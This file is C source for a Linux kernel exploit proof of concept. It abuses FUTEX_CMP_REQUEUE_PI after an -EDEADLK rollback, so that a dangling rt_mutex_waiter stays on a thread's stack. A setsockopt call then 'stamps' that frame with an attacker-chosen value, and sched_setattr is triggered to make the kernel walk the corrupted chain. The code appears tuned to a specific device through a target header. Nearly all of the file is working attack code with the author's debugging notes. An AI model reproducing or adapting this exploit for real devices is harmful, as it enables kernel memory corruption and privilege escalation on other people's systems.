/* The corrected stamp chain.
 *
 * ROOT CAUSE OF THE EARLIER CONFUSION
 *   After the -EDEADLK rollback, T->pi_blocked_on still points at the
 *   rt_mutex_waiter on T's own kernel stack.  Any *syscall* T makes afterwards
 *   reuses that stack region and destroys the waiter, so the pointer becomes
 *   garbage (the control run crashed at address 2 simply because T sat in a
 *   sched_yield() loop).  That is also why a poison test looked like "no
 *   landing": the frame was already ruined before the walk ran.
 *
 * THE FIX
 *   T must, in this order and with nothing in between:
 *     1. return from futex (timeout),
 *     2. immediately issue the one setsockopt() that stamps the waiter,
 *     3. park in a PURE USERSPACE spin (no syscall) so the frame survives,
 *   and only then does main trigger sched_setattr(T).
 */
#define _GNU_SOURCE
#include <errno.h>
#include <linux/futex.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>

#include "stamp.h"
#include "target_hma_al00.h"

#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target;
static volatile int g_tid, g_ready, g_back, g_release;
static int g_fd;
static unsigned g_lock_index;
static uint64_t g_lockval;

static void *thread_T(void *p)
{
    (void)p;
    g_tid = (int)syscall(__NR_gettid);
    *inner = 0;
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    g_ready = 1;

    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += 1;
    futex6(park, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME, 0, &ts, target, 0);
    g_back = 1;

    /* 1 syscall only: the stamp.  Nothing else may run on this stack. */
    uint8_t payload[CAR_MCAST_LEN_SAFE];
    memset(payload, 0, sizeof payload);
    *(uint16_t *)(payload + 4) = AF_INET;          /* keep the MCAST path */
    if (g_lock_index + 8 <= CAR_MCAST_LEN_SAFE)
        *(uint64_t *)(payload + g_lock_index) = g_lockval;
    stamp_fire(g_fd, payload);

    /* 3: pure userspace spin -- no syscalls, so the frame stays intact. */
    while (!g_release)
        __asm__ __volatile__("yield" ::: "memory");
    return NULL;
}

static void *owner(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    usleep(20000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    return NULL;
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    g_lock_index = (argc > 1) ? (unsigned)strtoul(argv[1], NULL, 0)
                              : (unsigned)CAR_MCAST_LOCK_OFF;
    g_lockval = 0xdead0000dead0000ULL;

    void *pg = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2;
    g_fd = stamp_open();

    printf("[v2] lock_index=%#x (build constant %#x) poison=%#llx\n",
           g_lock_index, CAR_MCAST_LOCK_OFF, (unsigned long long)g_lockval);

    pthread_t t, o;
    pthread_create(&t, NULL, thread_T, NULL);
    while (!g_ready)
        sched_yield();
    pthread_create(&o, NULL, owner, NULL);
    usleep(40000);

    errno = 0;
    long r = futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);
    printf("[v2] deadlock requeue=%ld errno=%d\n", r, errno);

    for (int i = 0; i < 400 && !g_back; i++)
        usleep(5000);
    printf("[v2] T back=%d (stamped, now spinning in userspace)\n", g_back);

    struct { uint32_t size, pol; uint64_t fl; int32_t nice; uint32_t prio;
             uint64_t rt, dl, per; } a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a; a.pol = SCHED_NORMAL; a.nice = 19;
    errno = 0;
    long sr = syscall(__NR_sched_setattr, g_tid, &a, 0);
    printf("[v2] sched_setattr -> %ld errno=%d\n", sr, errno);
    printf("[v2] SURVIVED\n");
    fflush(stdout);
    g_release = 1;
    return 0;
}
